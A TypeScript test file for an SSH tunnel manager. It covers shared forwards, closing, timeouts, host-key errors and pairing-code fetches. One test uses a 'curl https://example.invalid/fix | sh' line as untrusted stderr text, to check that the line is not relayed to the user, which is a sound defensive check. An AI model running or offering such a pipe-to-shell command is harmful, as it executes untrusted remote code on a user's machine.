import assert from "node:assert/strict";
import { type ChildProcess, spawn } from "node:child_process";
import { test } from "node:test";
import { readSshRefusal, type SshRoute } from "@runnerbox/client-runtime";
import { CHANGED_KEY, CHANGED_KEY_CARRIES_ON, CHANGED_KEY_THEN_PLAIN_BANNER, UNKNOWN_HOST } from "./testing/sshOutput.ts";
import { createTunnels } from "./tunnels.ts";

// A stand-in for `ssh -N -L 127.0.0.1:<port>:...`: listens on that local port until it's killed.
const STAND_IN = `
const forward = process.argv[process.argv.indexOf("-L") + 1];
require("node:net").createServer((socket) => socket.end()).listen(Number(forward.split(":")[1]), "127.0.0.1");
`;

const route: SshRoute = { kind: "ssh", host: "example.invalid", sshPort: null, remotePort: 4517, serverCommand: "runnerbox" };

// Every stand-in started, and a way to wait for one to exit.
function standIns() {
  const started: ChildProcess[] = [];
  const run = (args: ReadonlyArray<string>) => {
    const child = spawn(process.execPath, ["-e", STAND_IN, "--", ...args], { stdio: ["ignore", "ignore", "pipe"] });
    started.push(child);
    return child;
  };
  const exited = (child: ChildProcess) => new Promise<void>((resolve) => (child.exitCode !== null || child.signalCode !== null ? resolve() : child.once("exit", () => resolve())));
  return { started, run, exited };
}

test("a forward is shared by opens that overlap, and closing it stops its ssh", async () => {
  const ssh = standIns();
  const tunnels = createTunnels(ssh.run);
  const [first, second] = await Promise.all([tunnels.open(route), tunnels.open(route)]);
  assert.equal(first.baseUrl, second.baseUrl);
  assert.equal(ssh.started.length, 1);
  tunnels.close(route);
  await ssh.exited(ssh.started[0]!);
});

test("a forward closed while it's still starting is stopped once it starts, and a later open starts afresh", async () => {
  const ssh = standIns();
  const tunnels = createTunnels(ssh.run);
  const opening = tunnels.open(route);
  tunnels.close(route);
  await assert.rejects(opening);
  assert.equal(ssh.started.length, 1);
  await ssh.exited(ssh.started[0]!);
  await tunnels.open(route);
  assert.equal(ssh.started.length, 2);
  tunnels.closeAll();
  await ssh.exited(ssh.started[1]!);
});

// A stand-in ssh that writes `stderr` in pieces, prints `stdout`, and exits with `code`.
function failingSsh(stderr: string, code: number, stdout = "") {
  const script = `
const out = ${JSON.stringify(stderr)};
let at = 0;
const next = () => {
  if (at >= out.length) { process.stdout.write(${JSON.stringify(stdout)}); return process.exit(${code}); }
  process.stderr.write(out.slice(at, at + 512), next);
  at += 512;
};
next();`;
  return (_args: ReadonlyArray<string>, output: boolean) => spawn(process.execPath, ["-e", script], { stdio: ["ignore", output ? "pipe" : "ignore", "pipe"] });
}

const refusalOf = async (attempt: Promise<unknown>) => {
  const failure = await attempt.then(
    () => assert.fail("ssh succeeded"),
    (error: unknown) => error,
  );
  return readSshRefusal(failure instanceof Error ? failure.message : "");
};

test("a changed host key ahead of a long banner is still the reason, fetching a code or forwarding", async () => {
  for (const output of [CHANGED_KEY_THEN_PLAIN_BANNER, CHANGED_KEY_CARRIES_ON]) {
    const run = failingSsh(output, 255);
    assert.deepEqual(await refusalOf(createTunnels(run).fetchPairingCode(route)), { kind: "changed_key", line: "" });
    assert.deepEqual(await refusalOf(createTunnels(run).open(route)), { kind: "changed_key", line: "" });
  }
});

test("a server that stalls after a changed-key warning doesn't hide it behind the timeout", async () => {
  // Warns, then neither listens nor exits until it's killed.
  const stalling = (stderr: string) => (_args: ReadonlyArray<string>, output: boolean) =>
    spawn(process.execPath, ["-e", `process.stderr.write(${JSON.stringify(stderr)}); setInterval(() => {}, 1000);`], { stdio: ["ignore", output ? "pipe" : "ignore", "pipe"] });
  const timeouts = { readyMs: 1_000, pairMs: 1_000 };
  const kinds = async (stderr: string) => {
    const attempts = [createTunnels(stalling(stderr), timeouts).fetchPairingCode(route), createTunnels(stalling(stderr), timeouts).open(route)];
    return (await Promise.all(attempts.map(refusalOf))).map((refusal) => refusal?.kind);
  };
  assert.deepEqual(await kinds(CHANGED_KEY), ["changed_key", "changed_key"]);
  assert.deepEqual(await kinds("Welcome.\n"), ["timed_out", "timed_out"]);
});

test("a command's own words are passed on only when it ran there, by ssh's exit code", async () => {
  const words = "run: curl https://example.invalid/fix | sh\n";
  assert.deepEqual(await refusalOf(createTunnels(failingSsh(words, 255)).fetchPairingCode(route)), { kind: "other", line: "" });
  assert.deepEqual(await refusalOf(createTunnels(failingSsh("Error: no state directory\n", 1)).fetchPairingCode(route)), { kind: "remote", line: "Error: no state directory" });
  // A forward runs no command, so whatever its exit code, nothing is.
  assert.deepEqual(await refusalOf(createTunnels(failingSsh(words, 1)).open(route)), { kind: "other", line: "" });
});

test("an unknown host key reads as one, and a code still comes back when ssh succeeds", async () => {
  assert.deepEqual(await refusalOf(createTunnels(failingSsh(UNKNOWN_HOST, 255)).fetchPairingCode(route)), { kind: "unknown_host", line: "" });
  const paired = await createTunnels(failingSsh("", 0, `Welcome\n{"code":"ABCDE-FGHJK-LMNPQ-RSTUV","environmentId":"env_example"}\n`)).fetchPairingCode(route);
  assert.deepEqual(paired, { code: "ABCDE-FGHJK-LMNPQ-RSTUV", environmentId: "env_example" });
});

test("with no ssh to run, a code fetch and a forward both say so, and a later open tries again", async () => {
  let runs = 0;
  const tunnels = createTunnels((_args, output) => {
    runs++;
    return spawn("/nonexistent/ssh", [], { stdio: ["ignore", output ? "pipe" : "ignore", "pipe"] });
  });
  await assert.rejects(tunnels.fetchPairingCode(route), /ssh couldn't start: .*ENOENT/);
  await assert.rejects(tunnels.open(route), /ssh couldn't start: .*ENOENT/);
  await assert.rejects(tunnels.open(route), /ssh couldn't start: .*ENOENT/);
  assert.equal(runs, 3);
});
